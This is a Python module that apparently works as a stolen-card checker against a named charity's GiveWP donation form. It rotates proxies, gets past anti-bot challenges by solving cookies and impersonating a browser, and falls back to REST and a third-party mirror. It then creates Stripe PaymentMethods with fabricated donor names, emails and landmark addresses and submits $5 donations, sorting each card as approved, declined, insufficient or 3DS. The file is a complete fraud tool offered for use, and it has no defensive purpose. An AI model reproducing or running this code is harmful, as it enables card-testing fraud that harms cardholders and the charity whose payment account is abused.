"""CHARGE 1 -> $5.00 — GiveWP donation form via Stripe PaymentMethod.

Form data comes from the page; when an anti-bot gate answers instead, the same
markup is pulled from the WP REST endpoint for that slug. Nonce via admin-ajax,
PaymentMethod on the connected account, then give_process_donation over ajax.
GiveWP relays Stripe's decline message, so classification reads that text.

Proxy forms: ip:port, host:port:user:pass, scheme://host:port,
scheme://user:pass@host:port for http, https, socks4, socks5, socks5h.
Bare ip:port is tried as BARE_TYPE, then the other protocol, and the winner is
cached per host:port. Port 443 also tries https.

FAST_MODE=True: aiohttp only, 2 page steps, no mirror — for dead public lists.
FAST_MODE=False: browser/curl_cffi allowed, 4 page steps, mirror on — for
residential exits.

Stop: call request_stop(); check() aborts at the next stage boundary.
"""
import asyncio, base64, json, os, random, re, tempfile, time, uuid
from urllib.parse import urlparse, urljoin, unquote, quote

import aiohttp

try:
    from curl_cffi.requests import AsyncSession as _CffiSession
except Exception:
    _CffiSession = None

from .net import ProxyPool, generate_email, parse_card, USER_AGENTS

SITE = "https://www.brightercommunities.org/donate-form/"
AMOUNT = "5.00"
TRIES = 1
BUDGET = 20
TIMEOUT = aiohttp.ClientTimeout(total=15, sock_connect=6)
PM_URL = "https://api.stripe.com/v1/payment_methods"
DEBUG_DUMP = True

FAST_MODE = True
USE_MIRROR = not FAST_MODE
BARE_TYPE = "socks5"
_SCHEME_CACHE = {}              # "host:port" -> "http" | "https" | "socks5"

STOP = asyncio.Event()


def request_stop():
    STOP.set()


def clear_stop():
    STOP.clear()


FORM_ID_RES = (
    re.compile(r'id=["\']give-form-(\d+)-'),
    re.compile(r'data-id=["\'](\d+)-\d+["\']'),
    re.compile(r'give-form-(\d+)-1'),
)
PK_RE = re.compile(r'pk_(?:live|test)_[A-Za-z0-9]{20,}')
ACC_RE = re.compile(r'acct_[A-Za-z0-9]{6,}')
NONCE_RE = re.compile(r'"checkout_nonce"\s*:\s*"([^"]+)"')
TITLE_RE = re.compile(r"<title[^>]*>(.*?)</title>", re.S | re.I)
ERR_RE = re.compile(r'class=["\']give[-_]errors?["\'][^>]*>(.*?)(?:</div>|</p>|</span>)', re.S)
MIN_MSG_RE = re.compile(r'minimum custom donation amount for this form is\s*[^\d]*([\d.,]+)', re.I)
GATE_RE = re.compile(r"imunify|bot-protection|access denied by|cf_chl|just a moment", re.I)

BLOCK_MARKERS = ("blocked your IP", "Access Denied", "Attention Required",
                 "Just a moment", "Verifying you are human",
                 "Enable JavaScript and cookies", "cf-browser-verification",
                 "challenge-platform", "Checking your browser", "cf_chl_opt",
                 "Please turn JavaScript on", "One moment, please",
                 "imunify", "bot-protection")

BROWSER_HEADERS = {
    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,"
              "image/avif,image/webp,*/*;q=0.8",
    "accept-language": "en-GB,en;q=0.9",
    "cache-control": "no-cache",
    "pragma": "no-cache",
    "sec-fetch-dest": "document",
    "sec-fetch-mode": "navigate",
    "sec-fetch-site": "none",
    "sec-fetch-user": "?1",
    "upgrade-insecure-requests": "1",
}

ADDR = {
    "GB": [("SW1A 1AA", "London", "", "10 Downing St"),
           ("M1 1AE", "Manchester", "", "1 Piccadilly"),
           ("EH1 1YZ", "Edinburgh", "", "1 Royal Mile")],
    "IE": [("D02 X285", "Dublin", "", "1 Grafton St"),
           ("T12 XY2N", "Cork", "", "1 Patrick St")],
    "US": [("10080", "New York", "NY", "350 5th Ave"),
           ("90210", "Beverly Hills", "CA", "9601 Wilshire Blvd"),
           ("60601", "Chicago", "IL", "233 S Wacker Dr")],
    "CA": [("M5V 2T6", "Toronto", "ON", "290 Bremner Blvd")],
    "AU": [("2000", "Sydney", "NSW", "1 Macquarie St")],
}

EUR_COUNTRIES = ("GB", "IE")
PREFIX_COUNTRY = {"3": "US", "4": "US", "5": "US", "6": "US"}


class SiteError(Exception):
    pass


class Stopped(Exception):
    pass


class _Resp:
    __slots__ = ("status", "url", "text")

    def __init__(self, status, url, text):
        self.status, self.url, self.text = status, url, text


# ---------------------------------------------------------------- transports

class AiohttpTransport:
    def __init__(self, proxy_url):
        self.proxy_url = proxy_url
        self._s = None
        self._own = None

    async def start(self):
        kwargs = {"timeout": TIMEOUT,
                  "cookie_jar": aiohttp.CookieJar(unsafe=True),
                  "headers": {"user-agent": random.choice(USER_AGENTS)}}
        if self.proxy_url.startswith(("socks4", "socks5")):
            from aiohttp_socks import ProxyConnector
            self._own = ProxyConnector.from_url(self.proxy_url, ssl=False, rdns=True)
        else:
            self._own = aiohttp.TCPConnector(ssl=False)
            kwargs["proxy"] = self.proxy_url
        kwargs["connector"] = self._own
        self._s = aiohttp.ClientSession(**kwargs)

    async def get(self, url, headers=None):
        async with self._s.get(url, headers=headers or {},
                               allow_redirects=True) as r:
            return _Resp(r.status, str(r.url), await r.text())

    async def post(self, url, data=None, headers=None):
        async with self._s.post(url, data=data, headers=headers or {}) as r:
            return _Resp(r.status, str(r.url), await r.text())

    async def close(self):
        if self._s is not None:
            await self._s.close()
        if self._own is not None:
            self._own.close()


class CffiTransport:
    def __init__(self, proxy_url):
        self.proxy_url = proxy_url
        self._s = None

    async def start(self):
        proxies = {"http": self.proxy_url, "https": self.proxy_url}
        for imp in ("chrome", "chrome124", "chrome110"):
            try:
                self._s = _CffiSession(impersonate=imp, proxies=proxies,
                                       timeout=15, allow_redirects=True,
                                       verify=False)
                return
            except TypeError:
                continue
        self._s = _CffiSession(impersonate="chrome110", proxies=proxies,
                               timeout=15, verify=False)

    async def get(self, url, headers=None):
        r = await self._s.get(url, headers=headers or {}, allow_redirects=True)
        return _Resp(r.status_code, str(r.url), r.text)

    async def post(self, url, data=None, headers=None):
        r = await self._s.post(url, data=data, headers=headers or {},
                               allow_redirects=True)
        return _Resp(r.status_code, str(r.url), r.text)

    async def close(self):
        if self._s is not None:
            await self._s.close()


def _pw_proxy(proxy_url):
    u = urlparse(proxy_url)
    if not u.hostname:
        return None
    default = 1080 if u.scheme.startswith("socks") else 80
    cfg = {"server": f"{u.scheme}://{u.hostname}:{u.port or default}"}
    if u.username:
        cfg["username"] = unquote(u.username)
    if u.password:
        cfg["password"] = unquote(u.password)
    return cfg


class BrowserTransport:
    def __init__(self, proxy_url):
        self.proxy_url = proxy_url
        self._pw = self._browser = self._ctx = None

    async def start(self):
        from playwright.async_api import async_playwright
        self._pw = await async_playwright().start()
        args = ["--ignore-certificate-errors",
                "--disable-blink-features=AutomationControlled"]
        self._browser = await self._pw.chromium.launch(
            headless=True, proxy=_pw_proxy(self.proxy_url), args=args)
        self._ctx = await self._browser.new_context(
            ignore_https_errors=True, locale="en-GB",
            user_agent=random.choice(USER_AGENTS),
            viewport={"width": 1366, "height": 900})
        self._ctx.set_default_timeout(20000)
        self._ctx.set_default_navigation_timeout(20000)

    async def prime(self, url):
        page = await self._ctx.new_page()
        try:
            await page.goto(url, wait_until="domcontentloaded")
            for _ in range(6):
                html = await page.content()
                if "give-form" in html:
                    return html, page.url, "browser"
                await page.wait_for_timeout(800)
            return await page.content(), page.url, "browser-blocked"
        finally:
            await page.close()

    async def get(self, url, headers=None):
        r = await self._ctx.request.get(url, headers=headers or {}, max_redirects=5)
        return _Resp(r.status, r.url, await r.text())

    async def post(self, url, data=None, headers=None):
        try:
            r = await self._ctx.request.post(url, headers=headers or {}, form=data)
        except TypeError:
            r = await self._ctx.request.post(url, headers=headers or {}, data=data)
        return _Resp(r.status, r.url, await r.text())

    async def close(self):
        for obj, meth in ((self._browser, "close"), (self._pw, "stop")):
            if obj is not None:
                try:
                    await getattr(obj, meth)()
                except Exception:
                    pass


# ------------------------------------------------------------------- helpers

def _check_stop():
    if STOP.is_set():
        raise Stopped()


def _flip(scheme):
    return "http" if scheme.startswith("socks") else "socks5"


def _fix_proxy(url, scheme=None):
    """Return (url, bare). bare=True means no scheme was supplied."""
    u = (url or "").strip()
    if "://" in u:
        if u.startswith("socks5h://"):
            u = u.replace("socks5h://", "socks5://", 1)
        return u, False

    bits = u.split(":")
    hostport = ":".join(bits[:2])
    scheme = scheme or _SCHEME_CACHE.get(hostport, BARE_TYPE)
    if len(bits) == 2:
        u = f"{scheme}://{bits[0]}:{bits[1]}"
    elif len(bits) >= 4:
        u = f"{scheme}://{bits[2]}:{':'.join(bits[3:])}@{bits[0]}:{bits[1]}"
    else:
        u = f"{scheme}://{u}"
    return u, True


def _attr(html, name):
    m = re.search(r'\b%s=["\']([^"\']+)["\']' % re.escape(name), html, re.I)
    return m.group(1).strip() if m else None


def _input_value(html, name):
    for tag in re.findall(r'<input\b[^>]*\bname=["\']%s["\'][^>]*>' % re.escape(name),
                          html, re.I):
        m = re.search(r'\bvalue=["\']([^"\']*)["\']', tag, re.I)
        if m:
            return m.group(1)
    return None


def _form_id(html):
    for rx in FORM_ID_RES:
        m = rx.search(html)
        if m:
            return m.group(1)
    return _input_value(html, "give-form-id")


def _country(card, currency):
    if (currency or "").upper() == "EUR":
        return random.choice(EUR_COUNTRIES)
    return PREFIX_COUNTRY.get(card["number"][:1], "US")


def _addr(cc):
    postal, city, state, line1 = random.choice(ADDR.get(cc) or ADDR["US"])
    return postal, city, state, line1


def _gated(body):
    return bool(GATE_RE.search(body)) and "give-form" not in body


def _message(body):
    try:
        js = json.loads(body)
    except Exception:
        js = None
    if isinstance(js, dict):
        d = js.get("data")
        if isinstance(d, dict):
            for k in ("error", "message", "error_message"):
                v = d.get(k)
                if isinstance(v, str) and v.strip():
                    return v.strip()
        if isinstance(d, str) and d.strip():
            m = ERR_RE.search(d)
            if m:
                return re.sub(r"<[^>]+>", " ", m.group(1)).strip()[:200]
            txt = re.sub(r"<[^>]+>", " ", d)
            txt = re.sub(r"\s+", " ", txt).strip()
            if txt:
                return txt[:200]
        for k in ("message", "error", "detail"):
            v = js.get(k)
            if isinstance(v, str) and v.strip():
                return v.strip()[:200]
    m = ERR_RE.search(body)
    if m:
        return re.sub(r"<[^>]+>", " ", m.group(1)).strip()[:200]
    txt = re.sub(r"<script.*?</script>", " ", body, flags=re.S)
    txt = re.sub(r"<[^>]+>", " ", txt)
    return re.sub(r"\s+", " ", txt).strip()[:200]


def _classify(body):
    low = body.lower()
    if _gated(body) and "requires_action" not in low:
        return "BLOCKED", _message(body) or "anti-bot denial"
    flat = low.strip().strip('"')
    if flat == "success" or '"success":true' in low.replace(" ", ""):
        return "APPROVED", "donation approved"
    if "thank you" in low:
        return "APPROVED", "donation approved"
    if "requires_action" in low or "3d_secure" in low or "authentication_required" in low:
        return "3DS", "requires_action"
    msg = _message(body) or "no verdict"
    m = msg.lower()
    if "insufficient" in m:
        return "INSUFFICIENT", msg
    if "minimum custom donation" in m or "bad_minimum" in low:
        return "MINIMUM", msg
    if any(k in m for k in ("declined", "do not honor", "not permitted",
                            "pickup", "restricted", "invalid cvc",
                            "incorrect cvc", "expired", "incorrect number",
                            "no such issuer", "lost card", "stolen card",
                            "call issuer", "transaction not allowed")):
        return "DECLINED", msg
    return "DECLINED", msg


def _signature(html):
    m = TITLE_RE.search(html)
    title = re.sub(r"\s+", " ", m.group(1)).strip()[:60] if m else ""
    low = html.lower()
    probes = [k for k in ("wp-content", "wordpress", "cf-", "captcha",
                          "sucuri", "wordfence", "litespeed", "cloudflare",
                          "imunify", "i360", "js-challenge", "give-") if k in low]
    return title, ",".join(probes) or "-"


def _dump(html, url):
    if not DEBUG_DUMP:
        return ""
    try:
        p = os.path.join(tempfile.gettempdir(),
                         f"give_challenge_{int(time.time() * 1000)}.html")
        with open(p, "w", encoding="utf-8", errors="ignore") as f:
            f.write(f"<!-- {url} -->\n{html}")
        return p
    except Exception:
        return ""


def _bust(url):
    return f"{url}{'&' if '?' in url else '?'}nc={uuid.uuid4().hex[:8]}"


def _slug(url):
    return urlparse(url).path.rstrip("/").split("/")[-1] or ""


def _origin(url):
    u = urlparse(url)
    return f"{u.scheme}://{u.netloc}"


def _js_unescape(s):
    s = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), s)
    s = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), s)
    return (s.replace("\\/", "/").replace("\\'", "'")
             .replace('\\"', '"').replace("\\\\", "\\"))


def _js_eval(expr):
    out = ""
    for part in re.split(r"\s*\+\s*", expr.strip()):
        part = part.strip()
        m = re.fullmatch(r"""["'](.*)["']""", part, re.S)
        if m:
            out += _js_unescape(m.group(1))
            continue
        m = re.fullmatch(r"""(?:window\.)?btoa\(\s*["'](.*?)["']\s*\)""", part, re.S)
        if m:
            out += base64.b64encode(_js_unescape(m.group(1)).encode()).decode()
            continue
        m = re.fullmatch(r"""(?:window\.)?atob\(\s*["'](.*?)["']\s*\)""", part, re.S)
        if m:
            try:
                out += base64.b64decode(_js_unescape(m.group(1)) + "===").decode("utf-8", "ignore")
            except Exception:
                pass
            continue
        m = re.fullmatch(r"""String\.fromCharCode\(([\d,\s]+)\)""", part)
        if m:
            out += "".join(chr(int(x)) for x in re.findall(r"\d+", m.group(1)))
            continue
        m = re.fullmatch(r"""(?:unescape|decodeURIComponent)\(\s*["'](.*?)["']\s*\)""", part, re.S)
        if m:
            out += unquote(_js_unescape(m.group(1)))
            continue
        return None
    return out


COOKIE_SET_RE = re.compile(
    r"""(?:document(?:\.cookie|\[["']cookie["']\])|setCookie|createCookie)\s*[=(]\s*([^;]{1,240})""")


def _challenge_cookies(html):
    out = {}
    for m in COOKIE_SET_RE.finditer(html):
        expr = m.group(1).strip().rstrip(")").strip()
        val = _js_eval(expr)
        if not val or "=" not in val:
            continue
        name, _, v = val.partition("=")
        name, v = name.strip().strip("'\""), v.strip()
        if name and v:
            out[name] = v
    return out


def _redirect_target(html, base):
    m = re.search(r"""(?:location(?:\.href)?\s*=|location\.replace\(\s*|"""
                  r"""window\.location\s*=)\s*["']([^"']+)["']""", html)
    if not m:
        m = re.search(r'http-equiv=["\']refresh["\'][^>]*content=["\'][^"\']*'
                      r'url=([^"\';]+)', html, re.I)
    if not m:
        return None
    t = m.group(1).strip()
    if not t:
        return None
    return t if t.startswith(("http://", "https://")) else urljoin(base, t)


# ------------------------------------------------------------- page recovery

async def _rest_page(s, url):
    base, slug = _origin(url), _slug(url)
    for q in (f"?slug={quote(slug)}&_fields=content", f"?slug={quote(slug)}"):
        _check_stop()
        try:
            r = await s.get(base + "/wp-json/wp/v2/pages" + q,
                            {"accept": "application/json"})
        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            continue
        if r.status != 200 or _gated(r.text):
            continue
        try:
            js = json.loads(r.text)
        except Exception:
            continue
        if isinstance(js, list) and js:
            html = ((js[0] or {}).get("content") or {}).get("rendered") or ""
            if "give-form" in html:
                return html, url, "rest"
    return None


async def _mirror_page(s, url):
    if not USE_MIRROR:
        return None
    _check_stop()
    try:
        r = await s.get("https://api.allorigins.win/raw?url=" + quote(url, safe=""),
                        BROWSER_HEADERS)
    except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
        return None
    if r.status == 200 and "give-form" in r.text:
        return r.text, url, "mirror"
    return None


async def _page(s, url):
    html, final = "", url
    cookie_hdr = ""
    queue, seen = [url], set()
    steps = 2 if FAST_MODE else 4

    for _ in range(steps):
        _check_stop()
        if not queue:
            break
        target = queue.pop(0)
        if target in seen:
            continue
        seen.add(target)

        headers = dict(BROWSER_HEADERS)
        if not cookie_hdr and len(seen) == 1:
            headers["referer"] = "https://www.google.com/"
        if cookie_hdr:
            headers["cookie"] = cookie_hdr
            headers["referer"] = url
            headers["sec-fetch-site"] = "same-origin"

        r = await s.get(target, headers)
        html, final = r.text, r.url
        if r.status == 403:
            raise SiteError("site blocked (403)")
        if r.status >= 400:
            raise SiteError(f"page http {r.status}")
        if "give-form" in html:
            return html, final, "direct"
        if _gated(html):
            break

        ck = _challenge_cookies(html)
        if ck:
            cookie_hdr = "; ".join(f"{k}={v}" for k, v in ck.items())

        nxt = _redirect_target(html, final)
        if nxt and nxt not in seen:
            queue.append(nxt)
            await asyncio.sleep(random.uniform(0.5, 1.0))
            continue

        for src in re.findall(r'<script[^>]+src=["\']([^"\']+)["\']', html)[:1]:
            su = urljoin(final, src)
            if su in seen:
                continue
            seen.add(su)
            try:
                sr = await s.get(su, headers)
            except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
                continue
            ck2 = _challenge_cookies(sr.text)
            if ck2:
                cookie_hdr = "; ".join(f"{k}={v}" for k, v in ck2.items())
            n2 = _redirect_target(sr.text, su)
            if n2 and n2 not in seen:
                queue.append(n2)

        if len(seen) == 1:
            queue.append(_bust(url))
        await asyncio.sleep(random.uniform(0.6, 1.2))

    got = await _rest_page(s, url) or await _mirror_page(s, url)
    if got:
        return got

    path = _dump(html, final)
    title, probes = _signature(html)
    js = re.sub(r"\s+", " ", " ".join(
        re.findall(r"<script[^>]*>(.*?)</script>", html, re.S)))[:160]
    raise SiteError(f"no give form at {urlparse(final).path} ({len(html)}b) "
                    f"title={title!r} has={probes} dump={path} js={js!r}")


# ------------------------------------------------------------------ give ajax

async def _nonce(s, ajax, form_id, referer, host):
    headers = {"accept": "application/json, text/javascript, */*; q=0.01",
               "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
               "origin": host, "referer": referer, "x-requested-with": "XMLHttpRequest"}
    for action in ("give_donation_form_nonce", "give_donation_form_reset_all_nonce"):
        _check_stop()
        try:
            r = await s.post(ajax, {"action": action, "give_form_id": form_id}, headers)
        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            continue
        if r.status != 200 or _gated(r.text):
            continue
        txt = r.text
        try:
            js = json.loads(txt)
        except Exception:
            m = re.search(r'name=["\']give-form-hash["\'][^>]*value=["\']([^"\']+)["\']', txt)
            if m:
                return m.group(1)
            continue
        if not isinstance(js, dict):
            continue
        d = js.get("data")
        if isinstance(d, str) and d.strip() and d.strip() != "-1":
            return d.strip()
        if isinstance(d, dict):
            for k in ("give_form_hash", "nonce", "hash"):
                v = d.get(k)
                if isinstance(v, str) and v.strip():
                    return v.strip()
    return None


# ----------------------------------------------------------------------- flow

async def _flow(s, card, url, page=None, trace=None):
    trace = trace if trace is not None else []
    _check_stop()

    if page is not None:
        html, final, route = page
        trace.append(f"page:{route}")
        if "give-form" not in html:
            title, _ = _signature(html)
            raise SiteError(f"browser page has no form (title={title!r})")
    else:
        html, final, route = await _page(s, url)
        trace.append(f"page:{route}")

    host = _origin(final)
    ajax = f"{host}/wp-admin/admin-ajax.php"

    form_id = _form_id(html)
    if not form_id:
        raise SiteError("no form id on page")
    trace.append(f"form:{form_id}")

    pk = _attr(html, "data-publishable-key")
    if not pk:
        m = PK_RE.search(html)
        pk = m.group(0) if m else None
    if not pk:
        raise SiteError("no publishable key on page")
    trace.append("pk:ok")

    acc = _attr(html, "data-account")
    if not acc:
        m = ACC_RE.search(html)
        acc = m.group(0) if m else None
    trace.append(f"acct:{acc or 'none'}")

    currency = (_attr(html, "data-currency_code") or _attr(html, "data-currency-code") or "").upper()
    title = _input_value(html, "give-form-title") or "Donation Form"
    current_url = _input_value(html, "give-current-url") or url
    minimum = _input_value(html, "give-form-minimum")
    maximum = _input_value(html, "give-form-maximum") or "999999.99"

    amount = AMOUNT
    try:
        if minimum and float(minimum) > float(amount):
            amount = f"{float(minimum):.2f}"
    except ValueError:
        pass

    fhash = _input_value(html, "give-form-hash")
    if not fhash:
        fhash = await _nonce(s, ajax, form_id, current_url, host)
    if not fhash:
        m = NONCE_RE.search(html)
        fhash = m.group(1) if m else None
    if not fhash:
        raise SiteError("no form hash (nonce endpoint failed/blocked)")
    trace.append("nonce:ok")

    _check_stop()

    email = generate_email()
    name = f"james {uuid.uuid4().hex[:6]}"
    country = _country(card, currency)
    postal, city, state, line1 = _addr(country)
    guid, muid, sid = (str(uuid.uuid4()) for _ in range(3))

    pm_data = {"type": "card", "card[number]": card["number"],
               "card[cvc]": card["cvc"], "card[exp_month]": card["mm"],
               "card[exp_year]": card["yy"],
               "billing_details[name]": name,
               "billing_details[email]": email,
               "billing_details[address][country]": country,
               "billing_details[address][postal_code]": postal,
               "billing_details[address][line1]": line1,
               "billing_details[address][city]": city,
               "billing_details[address][state]": state,
               "guid": guid, "muid": muid, "sid": sid,
               "payment_user_agent":
                   "stripe.js/6902af745f; stripe-js-v3/6902af745f; split-card-element",
               "referrer": host, "time_on_page": str(random.randint(120000, 420000)),
               "client_attribution_metadata[client_session_id]": sid,
               "client_attribution_metadata[merchant_integration_source]": "elements",
               "client_attribution_metadata[merchant_integration_subtype]": "split-card-element",
               "client_attribution_metadata[merchant_integration_version]": "2017",
               "key": pk}
    pm_headers = {"accept": "application/json",
                  "content-type": "application/x-www-form-urlencoded",
                  "origin": "https://js.stripe.com",
                  "referer": "https://js.stripe.com/"}
    if acc:
        pm_data["_stripe_account"] = acc
        pm_headers["Stripe-Account"] = acc

    r = await s.post(PM_URL, pm_data, pm_headers)
    trace.append(f"pm:{r.status}")
    try:
        pm = json.loads(r.text)
    except Exception:
        raise SiteError(f"stripe non-JSON ({r.status})")

    if isinstance(pm, dict) and pm.get("error"):
        msg = (pm["error"] or {}).get("message") or "card rejected"
        code = (pm["error"] or {}).get("code") or ""
        if code in ("processing_error", "rate_limit", "api_error"):
            raise SiteError(msg)
        if "insufficient" in msg.lower():
            return "DECLINED", f"insufficient funds: {msg}"
        return "DECLINED", msg

    pm_id = pm.get("id") if isinstance(pm, dict) else None
    if not pm_id:
        raise SiteError("no payment method id")

    data = {"give-honeypot": "",
            "give-form-id-prefix": f"{form_id}-1",
            "give-form-id": form_id,
            "give-form-title": title,
            "give-current-url": current_url,
            "give-form-url": current_url,
            "give-form-minimum": minimum or "1.00",
            "give-form-maximum": maximum,
            "give-form-hash": fhash,
            "give-checkout-nonce": fhash,
            "give-price-id": "custom",
            "give-recurring-logged-in-only": "",
            "give-logged-in-only": "1",
            "_give_is_donation_recurring": "0",
            "give_recurring_donation_details": '{"give_recurring_option":"yes_donor"}',
            "give-amount": amount,
            "give_stripe_payment_method": pm_id,
            "payment-mode": "stripe",
            "give_first": name.split()[0],
            "give_last": name.split()[-1],
            "give_email": email,
            "card_name": name,
            "give_action": "purchase",
            "give-gateway": "stripe",
            "action": "give_process_donation",
            "give_ajax": "true"}

    headers = {"accept": "application/json, text/javascript, */*; q=0.01",
               "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
               "origin": host, "referer": current_url,
               "x-requested-with": "XMLHttpRequest"}

    st, msg = "ERROR", "no verdict"
    bumped = False
    for attempt in range(3):
        _check_stop()
        r = await s.post(ajax, data, headers)
        trace.append(f"process:{r.status}")
        st, msg = _classify(r.text)
        if st == "BLOCKED" and attempt < 2:
            await asyncio.sleep(random.uniform(0.8, 1.6))
            continue
        if st == "MINIMUM" and not bumped:
            m = MIN_MSG_RE.search(msg)
            if m:
                bumped = True
                data["give-amount"] = m.group(1).replace(",", ".")
                continue
        break

    if st == "BLOCKED":
        raise SiteError(f"blocked at checkout: {msg[:90]}")
    return st, msg


# ---------------------------------------------------------------------- entry

def capabilities():
    caps = {"curl_cffi": _CffiSession is not None, "playwright": False}
    try:
        import playwright  # noqa: F401
        caps["playwright"] = True
    except Exception:
        pass
    return caps


def _transport_chain(proxy_url):
    if FAST_MODE:
        return [AiohttpTransport]
    socks = proxy_url.startswith(("socks4", "socks5"))
    chain = []
    if not socks:
        if capabilities()["playwright"]:
            chain.append(BrowserTransport)
        if _CffiSession is not None:
            chain.append(CffiTransport)
    chain.append(AiohttpTransport)
    if socks and _CffiSession is not None:
        chain.append(CffiTransport)
    return chain


async def check(card_string: str, pool: ProxyPool, extra_sites=()):
    card = parse_card(card_string)
    if not card:
        return {"status": "ERROR", "response": "invalid card format", "trace": []}

    url = (extra_sites[0].strip() if extra_sites and extra_sites[0].strip() else SITE)
    if not url.startswith("http"):
        url = "https://" + url

    trace = []
    last = "no proxy available"

    for _ in range(TRIES):
        if STOP.is_set():
            return {"status": "STOPPED", "response": "stopped", "trace": trace}
        proxy = await pool.lease()
        if proxy is None:
            return {"status": "ERROR", "response": last, "trace": trace}

        raw = proxy.url
        purl, bare = _fix_proxy(raw)
        hostport = ":".join(raw.split(":")[:2])
        cands = [purl]
        if bare:
            cands.append(_fix_proxy(raw, _flip(purl.split("://", 1)[0]))[0])
            if raw.rstrip().endswith(":443"):
                cands.append(_fix_proxy(raw, "https")[0])

        done = stopped = False
        for cand in cands:
            for cls in _transport_chain(cand):
                if STOP.is_set():
                    stopped = True
                    break
                s = cls(cand)
                try:
                    await s.start()
                    page = await s.prime(url) if isinstance(s, BrowserTransport) else None
                    st, msg = await asyncio.wait_for(
                        _flow(s, card, url, page, trace), BUDGET)
                    done = True
                    if bare:
                        _SCHEME_CACHE[hostport] = cand.split("://", 1)[0]
                except Stopped:
                    stopped = True
                except asyncio.TimeoutError:
                    last = f"{cls.__name__}: budget {BUDGET}s"
                    trace.append(f"timeout:{cls.__name__}")
                except (SiteError, aiohttp.ClientError, OSError) as e:
                    detail = str(e) or type(e).__name__
                    last = f"{cls.__name__}: {detail}"
                    trace.append(f"fail:{cls.__name__}")
                except Exception as e:
                    last = f"{cls.__name__}: {type(e).__name__}: {e}"
                    trace.append(f"fail:{cls.__name__}")
                finally:
                    try:
                        await s.close()
                    except Exception:
                        pass
                if done or stopped:
                    break
            if done or stopped:
                break

        if done:
            await pool.release(proxy)
            return {"status": st, "response": msg, "site": url,
                    "proxy": proxy.label, "trace": trace}

        if stopped:
            await pool.release(proxy)
            return {"status": "STOPPED", "response": "stopped",
                    "site": url, "trace": trace}

        await pool.report_fail(proxy)
        await pool.release(proxy)

    if STOP.is_set():
        return {"status": "STOPPED", "response": "stopped", "trace": trace}
    return {"status": "ERROR", "response": last, "site": url, "trace": trace}


async def prepare(pool: ProxyPool):
    clear_stop()
    return capabilities()


async def selftest(pool: ProxyPool, card_string="4242424242424242|12|30|123"):
    res = await check(card_string, pool)
    res["caps"] = capabilities()
    return res